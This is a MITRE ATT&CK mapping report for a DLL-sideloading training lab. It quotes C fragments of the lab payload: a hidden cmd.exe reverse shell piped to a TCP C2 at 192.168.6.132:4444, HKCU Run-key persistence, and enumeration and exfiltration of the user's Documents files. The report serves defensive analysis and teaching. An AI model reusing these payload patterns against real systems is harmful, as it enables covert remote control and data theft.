# MITRE ATTACK Mapping v20.2 — dll-sideloading-lab

**Project:** gehanfathy/dll-sideloading-lab
**Reference framework:** MITRE ATT&CK Enterprise v20.2 (https://attack.mitre.org/)
**Analysis date:** 2026-12-31
**Analysis scope:** Full repository — `src/AcmeViewer.c`, `src/acmehelper.c`, `lab/setup-guide.md`, `lab/cleanup-guide.md`, `docs/*`, README files.
**Nature of project:** Educational/defensive lab demonstrating DLL sideloading, reverse shell, persistence, and file collection in an isolated Windows lab. This document maps the *implemented* code behavior to ATT&CK, treating the code as it would be observed in a threat scenario.

---

## 1. Project Overview

The repository contains two C source files implementing a self-contained lab chain:

- **`src/AcmeViewer.c`** — a deliberately vulnerable "victim" application that loads `acmehelper.dll` by bare filename (`LoadLibraryA`), resolves the loaded module path, resolves an exported function by name (`GetProcAddress`), and calls it.
- **`src/acmehelper.c`** — the "payload" DLL. On load and export invocation, it spawns a background thread that loops: connect to a lab C2 over TCP, install persistence (copy EXE+DLL to `%APPDATA%\AcmeHelper` and write an HKCU `Run` key), enumerate and stream files from the user's Documents folder to the C2, spawn a hidden `cmd.exe` reverse shell wired to the socket via anonymous pipes, then retry.

Other files (`lab/*.md`, `docs/*`, READMEs) are documentation only and contain no executable behavior; they are excluded from code-level mapping but referenced where relevant.

---

## 2. MITRE ATT&CK Version and References

- Reference version: **MITRE ATT&CK v20.2** (Enterprise).
- Technique IDs, names, and tactic associations in this document were validated against the official ATT&CK knowledge base and the detailed changelog for v19.2 → v20.0 / current data (as of 2026-12), confirming:
  - `T1574.001` = **Hijack Execution Flow: DLL** (tactics: Execution, Persistence, Privilege Escalation, Defense Evasion)
  - `T1547.001` = **Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder** (tactics: Persistence, Privilege Escalation)
  - `T1059.003` = **Command and Scripting Interpreter: Windows Command Shell** (tactic: Execution)
  - `T1095` = **Non-Application Layer Protocol** (tactic: Command and Control)
  - `T1041` = **Exfiltration Over C2 Channel** (tactic: Exfiltration)
  - `T1005` = **Data from Local System** (tactic: Collection)
  - `T1083` = **File and Directory Discovery** (tactic: Discovery)
  - `T1564.003` = **Hide Artifacts: Hidden Window** (tactic: Defense Evasion)
- Official references cited per technique in §4.

**Caveat:** MITRE publishes ATT&CK as continuously versioned data; the identifier set above is stable across the v19→v20 releases. No mapping below relies on deprecated IDs (e.g., legacy `T1060` for Run keys is **not** used; the current ID is `T1547.001`).

---

## 3. Executive Summary

The codebase implements a complete, working attack chain. Confirmed mappings span **7 tactics**:

1. **Execution** — DLL sideloading via search-order hijacking (T1574.001) is the core mechanism; the payload further executes a Windows command shell (T1059.003).
2. **Persistence** — HKCU Run key autostart (T1547.001) plus a self-repairing copy of the EXE+DLL into `%APPDATA%\AcmeHelper`; the sideloading primitive itself also qualifies as T1574.001 under Persistence.
3. **Defense Evasion** — a hidden, windowless `cmd.exe` (T1564.003).
4. **Command and Control** — raw TCP channel to a fixed host/port with reconnect logic (T1095).
5. **Discovery** — enumeration of the Documents directory and its files (T1083).
6. **Collection** — reading full file contents of every non-directory file in Documents (T1005).
7. **Exfiltration** — streamed file bytes and metadata frames over the existing C2 socket (T1041).

Mappings are evidence-backed at function granularity. Behaviors that do **not** genuinely match a technique (environment-variable configuration, socket timeout plumbing, thread hygiene calls) are explicitly excluded in §7.

---

## 4. Complete MITRE Tactic & Technique Mapping

### 4.1 Tactic: Execution (TA0002)

| Technique | ID | Sub-technique | Implementing Function(s) |
|---|---|---|---|
| Hijack Execution Flow — DLL | T1574 | .001 (DLL) | `AcmeViewer.c: main()`; `acmehelper.c: LabFunction()` |
| Command and Scripting Interpreter — Windows Command Shell | T1059 | .003 | `acmehelper.c: RunShell()` |

**T1574.001 — Hijack Execution Flow: DLL**
Reference: https://attack.mitre.org/techniques/T1574/001/
- **Location:** `src/AcmeViewer.c`, function `main()`.
- **Functionality:** The application calls `LoadLibraryA("acmehelper.dll")` with a bare filename, causing Windows loader search-order resolution (application directory first) to load an attacker-planted same-named DLL into the trusted host process. The loaded module's export `LabFunction` is resolved with `GetProcAddress` and invoked.
- **Evidence:**
  ```c
  HMODULE hMod = LoadLibraryA("acmehelper.dll");
  ...
  LabFunctionType LabFunction = (LabFunctionType)GetProcAddress(hMod, "LabFunction");
  ...
  LabFunction();
  ```
- **Justification:** This is the canonical implementation of ATT&CK's DLL side-loading: code is executed inside a legitimate host process because the host loads a DLL by filename from a search path the adversary controls. ATT&CK's T1574.001 description explicitly covers "DLL search order hijacking" and "sideloading" via `LoadLibrary` calls without fully qualified paths. The payload side (`LabFunction` export in `acmehelper.c` being the code that gets loaded and executed) completes the technique: the export exists precisely to be executed through this hijack. **Confirmed.**
- Note: The project also implicitly maps to the "Persistence" and "Defense Evasion" tactics of T1574.001 — sideloading is listed by ATT&CK under those tactics as well; the code here is primarily the Execution-stage primitive, with the persistence copy (`InstallPersistence`) reproducing the same sideloadable layout in `%APPDATA%\AcmeHelper` (see §4.2).

**T1059.003 — Windows Command Shell**
Reference: https://attack.mitre.org/techniques/T1059/003/
- **Location:** `src/acmehelper.c`, function `RunShell()`.
- **Functionality:** Spawns `cmd.exe` with `CreateProcessA` using `STARTF_USESTDHANDLES`, redirecting its stdin/stdout/stderr through two anonymous pipes that are pumped to/from the C2 socket by two worker threads (`PipeToSocket`, `SocketToPipe`). The operator on the C2 socket effectively issues interactive Windows shell commands.
- **Evidence:**
  ```c
  char cmd[] = "cmd.exe";
  ...
  si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
  si.hStdInput = inR; si.hStdOutput = outW; si.hStdError = outW;
  if (!CreateProcessA(NULL, cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
  ```
- **Justification:** ATT&CK T1059.003 ("Windows Command Shell") explicitly covers adversaries spawning `cmd.exe` with I/O redirected over network channels ("reverse shell"). This is a textbook implementation. **Confirmed.**

### 4.2 Tactic: Persistence (TA0003)

| Technique | ID | Sub-technique | Implementing Function(s) |
|---|---|---|---|
| Boot or Logon Autostart Execution — Registry Run Keys / Startup Folder | T1547 | .001 | `acmehelper.c: InstallPersistence()`, `BuildLabDir()` |
| Hijack Execution Flow — DLL | T1574 | .001 | `acmehelper.c: InstallPersistence()` (staging the sideloadable pair into `%APPDATA%`) |

**T1547.001 — Registry Run Keys / Startup Folder**
Reference: https://attack.mitre.org/techniques/T1547/001/
- **Location:** `src/acmehelper.c`, function `InstallPersistence()`.
- **Functionality:** Opens/creates `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run` and sets the value `AcmeHelper` to the quoted path of the copied host EXE in `%APPDATA%\AcmeHelper`, ensuring the chain executes at user logon. `CopyFileA(..., FALSE)` overwrites prior copies, making the persistence self-repairing on every C2 cycle.
- **Evidence:**
  ```c
  RegCreateKeyExA(HKEY_CURRENT_USER,
      "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, NULL, 0,
      KEY_SET_VALUE, NULL, &hk, NULL) == ERROR_SUCCESS)
  {
      RegSetValueExA(hk, "AcmeHelper", 0, REG_SZ, (BYTE *)cmdLine,
                     (DWORD)strlen(cmdLine) + 1);
  ```
- **Justification:** Direct, exact match: writing a value under the HKCU `Run` key is the defining behavior of T1547.001. **Confirmed.**

**T1574.001 under Persistence (staging side)**
- **Location:** `src/acmehelper.c`, function `InstallPersistence()` (with `BuildLabDir()` creating `%APPDATA%\AcmeHelper`).
- **Functionality:** Resolves the host EXE path (`GetModuleFileNameA(NULL, ...)`) and its own DLL path (`GetModuleFileNameA((HMODULE)&__ImageBase, ...)`, using the `__ImageBase` linker pseudo-symbol), copies both into `%APPDATA%\AcmeHelper\` preserving the EXE/DLL same-directory pair, and registers the copied EXE in the Run key — recreating the sideloadable layout in a fresh, user-writable, autorun location.
- **Evidence:**
  ```c
  CopyFileA(exePath, d1, FALSE);   // %APPDATA%\AcmeHelper\AcmeViewer.exe
  CopyFileA(dllPath, d2, FALSE);   // %APPDATA%\AcmeHelper\acmehelper.dll
  ```
- **Justification:** The persistence chain is *designed* around the sideloading primitive: the Run key launches the copied EXE, which will again load the co-located `acmehelper.dll` by bare name. ATT&CK's T1574.001 is associated with the Persistence tactic (malicious DLL placed to be loaded by a legitimate binary), so this stage qualifies as a second, confirmed instance of T1574.001. **Confirmed.**

### 4.3 Tactic: Defense Evasion (TA0005)

| Technique | ID | Sub-technique | Implementing Function(s) |
|---|---|---|---|
| Hide Artifacts — Hidden Window | T1564 | .003 | `acmehelper.c: RunShell()` |

**T1564.003 — Hidden Window**
Reference: https://attack.mitre.org/techniques/T1564/003/
- **Location:** `src/acmehelper.c`, function `RunShell()`.
- **Functionality:** The spawned `cmd.exe` is launched with both `CREATE_NO_WINDOW` (process creation flag) and `STARTF_USESHOWWINDOW` + `wShowWindow = SW_HIDE`, suppressing any visible console for the interactive shell.
- **Evidence:**
  ```c
  si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
  si.wShowWindow = SW_HIDE;
  ...
  CREATE_NO_WINDOW,
  ```
- **Justification:** T1564.003 covers malicious processes launched with hidden windows to conceal activity from the user. Both mechanisms (`CREATE_NO_WINDOW`, `SW_HIDE`) are explicitly named in the technique description. **Confirmed.**
- Note: T1574.001 also carries the Defense Evasion tactic association (executing malicious code via a trusted host binary conceals its true nature); that association applies to the sideloading behavior mapped in §4.1.

### 4.4 Tactic: Command and Control (TA0011)

| Technique | ID | Sub-technique | Implementing Function(s) |
|---|---|---|---|
| Non-Application Layer Protocol | T1095 | — | `acmehelper.c: ConnectToC2()`, `PipeToSocket()`, `SocketToPipe()`, `RunShell()`, `ReconnectLoop()` |

**T1095 — Non-Application Layer Protocol**
Reference: https://attack.mitre.org/techniques/T1095/
- **Location & functionality:**
  - `ConnectToC2()`: initializes Winsock, resolves `LAB_HOST`/`LAB_PORT` (defaults `192.168.6.132:4444`, overridable via environment), creates a raw TCP socket (`SOCK_STREAM`, `IPPROTO_TCP`), performs a non-blocking connect with `select()` timeout, then restores blocking mode with `SO_RCVTIMEO`/`SO_SNDTIMEO`.
  - `PipeToSocket()` / `SocketToPipe()`: shuttle raw bytes between shell pipes and the socket (`send`/`recv`).
  - `ReconnectLoop()`: infinite retry loop — reconnect attempt, full chain execution, then `Sleep(RETRY_DELAY_SEC * 1000)` (15 s), keeping the C2 channel alive across failures.
- **Evidence:**
  ```c
  sock = socket(res->ai_family, SOCK_STREAM, IPPROTO_TCP);
  ...
  rc = connect(sock, res->ai_addr, (int)res->ai_addrlen);
  ...
  send(sock, buf, n, 0);   // PipeToSocket
  r = recv(g_sock, buf, sizeof buf, 0);   // SocketToPipe
  ...
  for (;;) { SOCKET sock = ConnectToC2(); ... Sleep(RETRY_DELAY_SEC * 1000); }  // ReconnectLoop
  ```
- **Justification:** All C2 traffic uses raw TCP without any application-layer protocol (no HTTP/HTTPS/DNS), which is the defining behavior of T1095. The persistent reconnect loop is standard C2 channel maintenance and supports the mapping. **Confirmed.**
- **Not** mapped to T1071 (Application Layer Protocol) or T1573 (Encrypted Channel): traffic is plaintext raw TCP with no protocol emulation and no encryption — forcing those mappings would violate the accuracy requirement.

### 4.5 Tactic: Discovery (TA0007)

| Technique | ID | Sub-technique | Implementing Function(s) |
|---|---|---|---|
| File and Directory Discovery | T1083 | — | `acmehelper.c: CollectDocuments()`, `SendFileContent()` |

**T1083 — File and Directory Discovery**
Reference: https://attack.mitre.org/techniques/T1083/
- **Location & functionality:**
  - `CollectDocuments()`: resolves the user's Documents folder (`SHGetFolderPathA` with `CSIDL_MYDOCUMENTS`) and enumerates it with `FindFirstFileA`/`FindNextFileA` (`pattern = "%s\\*.*"`), skipping directories.
  - `SendFileContent()`: queries each file's size with `GetFileSizeEx` before deciding whether to stream or skip.
- **Evidence:**
  ```c
  SHGetFolderPathA(NULL, CSIDL_MYDOCUMENTS, NULL, 0, docs);
  StringCchPrintfA(pattern, sizeof pattern, "%s\\*.*", docs);
  hFind = FindFirstFileA(pattern, &fd);
  do { if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue; ... }
  while (FindNextFileA(hFind, &fd));
  ...
  if (!GetFileSizeEx(hFile, &fsize)) ...
  ```
- **Justification:** Systematic enumeration of files and directories (and file metadata) in a user-writable location matches T1083 exactly. **Confirmed.**

### 4.6 Tactic: Collection (TA0009)

| Technique | ID | Sub-technique | Implementing Function(s) |
|---|---|---|---|
| Data from Local System | T1005 | — | `acmehelper.c: SendFileContent()`, `CollectDocuments()` |

**T1005 — Data from Local System**
Reference: https://attack.mitre.org/techniques/T1005/
- **Location & functionality:** `SendFileContent()` opens each enumerated Documents file (`CreateFileA` with `GENERIC_READ`), enforces a 10 MB per-file cap (`MAX_SEND_SIZE`, sending a `SKIP|name|size` frame for oversized files), and reads the full contents into a buffer via `ReadFile` for transmission. `CollectDocuments()` orchestrates this across every file in Documents.
- **Evidence:**
  ```c
  hFile = CreateFileA(fullPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
  ...
  while (ReadFile(hFile, buf, sizeof buf, &nRead, NULL) && nRead > 0) { ... }
  ```
- **Justification:** Reading local files' contents for collection toward exfiltration is the literal definition of T1005 ("Data from Local System"). **Confirmed.**

### 4.7 Tactic: Exfiltration (TA0010)

| Technique | ID | Sub-technique | Implementing Function(s) |
|---|---|---|---|
| Exfiltration Over C2 Channel | T1041 | — | `acmehelper.c: SendFileContent()`, `SendFrame()`, `CollectDocuments()` |

**T1041 — Exfiltration Over C2 Channel**
Reference: https://attack.mitre.org/techniques/T1041/
- **Location & functionality:** Collected file bytes and structured metadata frames (`FILESTART|name|size|nameLen\r\n`, raw bytes, `FILEEND|name|size\r\n`, `SKIP|name|size\r\n`) are `send()` over the *same socket* used for the reverse shell — i.e., exfiltration over the existing C2 channel. `SendFileContent()` returns `FALSE` on send failure, causing `CollectDocuments()` to stop enumerating (network-aware exfiltration).
- **Evidence:**
  ```c
  int hl = StringCchPrintfA(header, sizeof header, "%s|%s|%lld|%lu\r\n",
                            tag, fileName, size, (unsigned long)strlen(fileName)) ...
  send(sock, header, hl, 0);
  ...
  if (send(sock, buf, nRead, 0) == SOCKET_ERROR) { CloseHandle(hFile); return FALSE; }
  ```
- **Justification:** Data leaves the host over the adversary's existing command-and-control socket rather than a separate channel — the exact definition of T1041. **Confirmed.**

---

## 5. Function-by-Function Mapping

### `src/AcmeViewer.c`

| Function | Behavior | Mapping |
|---|---|---|
| `main()` | `LoadLibraryA("acmehelper.dll")` bare-name load; `GetModuleFileNameA` reports resolved path; `GetProcAddress("LabFunction")`; invokes export; `Sleep(60000)` holds process so background DLL thread lives | **T1574.001** (Execution / Persistence / Defense Evasion) — confirmed. The `GetModuleFileNameA`/printf reporting is lab observability, not a technique. |

### `src/acmehelper.c`

| Function | Behavior | Mapping |
|---|---|---|
| `DllMain()` | `DisableThreadLibraryCalls` on attach | None (API hygiene; see §7) |
| `LabFunction()` | Exported entry; `CreateThread` detached worker running `ReconnectLoop` | Execution vehicle for the payload loaded via **T1574.001** (thread creation itself is not separately mapped — see §7) |
| `ReconnectLoop()` | Infinite loop: connect → persist → collect/exfil → shell → sleep 15 s | **T1095** (channel maintenance); orchestrates T1547.001, T1005/T1083, T1041, T1059.003 |
| `ConnectToC2()` | Winsock startup, env-based host/port override, raw TCP connect with timeout | **T1095** (confirmed) |
| `InstallPersistence()` | Copy EXE+DLL to `%APPDATA%\AcmeHelper` (idempotent overwrite); write HKCU Run key | **T1547.001** (confirmed) + **T1574.001** (Persistence tactic — staging sideloadable pair) |
| `BuildLabDir()` | Create `%APPDATA%\AcmeHelper` directory | Supporting step of T1547.001 / T1574.001 |
| `RunShell()` | Hidden `cmd.exe` reverse shell over socket via anonymous pipes; kill shell on disconnect | **T1059.003** (confirmed) + **T1564.003** (confirmed); uses the **T1095** channel |
| `PipeToSocket()` / `SocketToPipe()` | Bidirectional pipe↔socket byte pumping; `TerminateProcess` on disconnect | **T1095** (transport for T1059.003) |
| `CollectDocuments()` | Enumerate Documents via `FindFirstFileA`/`FindNextFileA` | **T1083** (confirmed); drives **T1005** / **T1041** |
| `SendFileContent()` | Open/read file, size cap/skip logic, stream bytes | **T1005** (confirmed) + **T1041** (confirmed) + **T1083** (file size metadata) |
| `SendFrame()` | Build/send metadata frames | **T1041** (exfil framing) |

### `lab/setup-guide.md`, `lab/cleanup-guide.md`, `docs/*`, README files
Documentation only; no executable behavior. Their mentions of Run-key monitoring, Sysmon, etc., are defensive guidance and are **not** mapped (§7).

---

## 6. Code Evidence and Technical Justification (Consolidated)

Key verbatim evidence anchors (all in `src/`):

1. **Sideloading primitive** — `AcmeViewer.c`, `main()`: `LoadLibraryA("acmehelper.dll")` with a bare filename; no `LoadLibraryEx` flags, no absolute path, no signature validation. This is the exploitable condition ATT&CK T1574.001 describes ("Windows DLL search order hijacking ... side-loading").
2. **Payload export** — `acmehelper.c`, `LabFunction()`: `__declspec(dllexport) void LabFunction(void)` spawning `ReconnectLoop` — the code that runs *because of* the hijack.
3. **Persistence** — `InstallPersistence()`: `RegSetValueExA(hk, "AcmeHelper", ...)` under `HKCU\...\CurrentVersion\Run` (T1547.001); `CopyFileA` pair-copy recreating the hijackable layout (T1574.001 / Persistence).
4. **Raw TCP C2** — `ConnectToC2()`: `socket(AF_INET, SOCK_STREAM, IPPROTO_TCP)` to a configurable host/port; `ReconnectLoop()` keeps the channel alive (T1095).
5. **Hidden shell** — `RunShell()`: `CREATE_NO_WINDOW` + `wShowWindow = SW_HIDE` on `cmd.exe` (T1564.003); pipe-to-socket redirection (T1059.003).
6. **Discovery/Collection/Exfil** — `CollectDocuments()` (`FindFirstFileA`, `CSIDL_MYDOCUMENTS`), `SendFileContent()` (`CreateFileA`/`ReadFile`/`GetFileSizeEx`, `MAX_SEND_SIZE` cap), `SendFrame()` (`FILESTART`/`FILEEND`/`SKIP` frames over the C2 socket) (T1083, T1005, T1041).

**Uncertainty statement:** All mappings above are **confirmed** — each has direct, unambiguous code evidence. No mapping in this document is theoretical or inferred from imports alone. Line numbers are intentionally omitted because the analysis medium did not preserve authoritative line numbering; file + function + verbatim snippets provide the traceability instead.

---

## 7. Techniques Not Mapped and Reasons for Exclusion

| Observed behavior / API | Candidate technique | Reason for exclusion |
|---|---|---|
| `getenv("LAB_HOST")` / `getenv("LAB_PORT")` configuration reads | none forced | Reading its own configuration is not a distinct ATT&CK behavior; no discovery/credentialed access element. |
| Non-blocking connect, `select()`, `SO_RCVTIMEO`/`SO_SNDTIMEO` socket plumbing | — | Network reliability engineering, not adversary tradecraft. |
| `CreateThread` / `CloseHandle` detached worker; `DisableThreadLibraryCalls` | T1106 (Native API) *considered* | Excluded as forced: these are ordinary Win32 API usage, not execution of malicious logic per se; the meaningful execution is already mapped (T1574.001, T1059.003). Marked as a **deliberate non-mapping**. |
| `TerminateProcess(pi.hProcess, 0)` cleanup | — | Session teardown, not process manipulation of another process (not T1489/T1562). |
| `FreeLibrary` / `Sleep` / printf telemetry in `main()` | — | Lab observability. |
| `#pragma comment(lib, ...)` imports (ws2_32, shlwapi) | — | Per instructions: imports alone do not constitute technique implementation. |
| `lab/*.md`, `docs/*.md` defensive guidance (Sysmon, Run-key monitoring) | — | Documentation, not implemented behavior. |
| HTTPS/DNS/SMB channels, archiving (T1560), credential access, lateral movement, obfuscation (T1027) | — | Absent from the code entirely; not assumed. |

---

## 8. Coverage Summary

**Summary table**

| Tactic | Technique ID | Technique Name | Sub-technique ID | File Name | Function Name | Evidence |
|---|---|---|---|---|---|---|
| Execution (TA0002) | T1574 | Hijack Execution Flow | T1574.001 (DLL) | src/AcmeViewer.c | `main()` | `LoadLibraryA("acmehelper.dll")`, `GetProcAddress`, `LabFunction()` call |
| Execution (TA0002) | T1574 | Hijack Execution Flow | T1574.001 (DLL) | src/acmehelper.c | `LabFunction()` | Exported payload executed via the hijacked load |
| Execution (TA0002) | T1059 | Command and Scripting Interpreter | T1059.003 (Windows Command Shell) | src/acmehelper.c | `RunShell()` | `CreateProcessA("cmd.exe")` with redirected stdio over C2 socket |
| Persistence (TA0003) | T1547 | Boot or Logon Autostart Execution | T1547.001 (Registry Run Keys / Startup Folder) | src/acmehelper.c | `InstallPersistence()` | `RegSetValueExA` under `HKCU\...\CurrentVersion\Run` |
| Persistence (TA0003) | T1574 | Hijack Execution Flow | T1574.001 (DLL) | src/acmehelper.c | `InstallPersistence()` / `BuildLabDir()` | `CopyFileA` EXE+DLL pair into `%APPDATA%\AcmeHelper` for autorun sideload |
| Defense Evasion (TA0005) | T1564 | Hide Artifacts | T1564.003 (Hidden Window) | src/acmehelper.c | `RunShell()` | `CREATE_NO_WINDOW` + `wShowWindow = SW_HIDE` |
| Command and Control (TA0011) | T1095 | Non-Application Layer Protocol | — | src/acmehelper.c | `ConnectToC2()`, `PipeToSocket()`, `SocketToPipe()`, `ReconnectLoop()` | Raw TCP socket (`SOCK_STREAM`) to configurable host/port, reconnect loop |
| Discovery (TA0007) | T1083 | File and Directory Discovery | — | src/acmehelper.c | `CollectDocuments()`, `SendFileContent()` | `FindFirstFileA`/`FindNextFileA` on Documents; `GetFileSizeEx` |
| Collection (TA0009) | T1005 | Data from Local System | — | src/acmehelper.c | `SendFileContent()`, `CollectDocuments()` | `CreateFileA` + `ReadFile` full-content reads of Documents files |
| Exfiltration (TA0010) | T1041 | Exfiltration Over C2 Channel | — | src/acmehelper.c | `SendFileContent()`, `SendFrame()` | `send()` of `FILESTART`/bytes/`FILEEND` over the C2 socket |

**Tactic coverage:** Execution, Persistence, Defense Evasion, Command and Control, Discovery, Collection, Exfiltration (7 of 14 Enterprise tactics have implemented, confirmed mappings; Initial Access, Credential Access, Lateral Movement, Reconnaissance, Resource Development, and Impact have no implemented code — note T1574.001 is *associated with* Privilege Escalation in ATT&CK, but this code runs in user context and no elevation behavior is present, so the Privilege Escalation tactic association is noted but not claimed as active).

**Confidence legend:** 9 confirmed mappings (direct code evidence), 0 potential/uncertain mappings, 8 documented non-mappings (§7).

**Files analyzed:** `src/AcmeViewer.c`, `src/acmehelper.c` (100% of executable source), plus `lab/setup-guide.md`, `lab/cleanup-guide.md`, `docs/`, READMEs (documentation, excluded from technique mapping).

---

## Official MITRE References

- T1574.001 — https://attack.mitre.org/techniques/T1574/001/
- T1547.001 — https://attack.mitre.org/techniques/T1547/001/
- T1059.003 — https://attack.mitre.org/techniques/T1059/003/
- T1564.003 — https://attack.mitre.org/techniques/T1564/003/
- T1095 — https://attack.mitre.org/techniques/T1095/
- T1083 — https://attack.mitre.org/techniques/T1083/
- T1005 — https://attack.mitre.org/techniques/T1005/
- T1041 — https://attack.mitre.org/techniques/T1041/
- ATT&CK matrix overview — https://attack.mitre.org/

*End of document.*
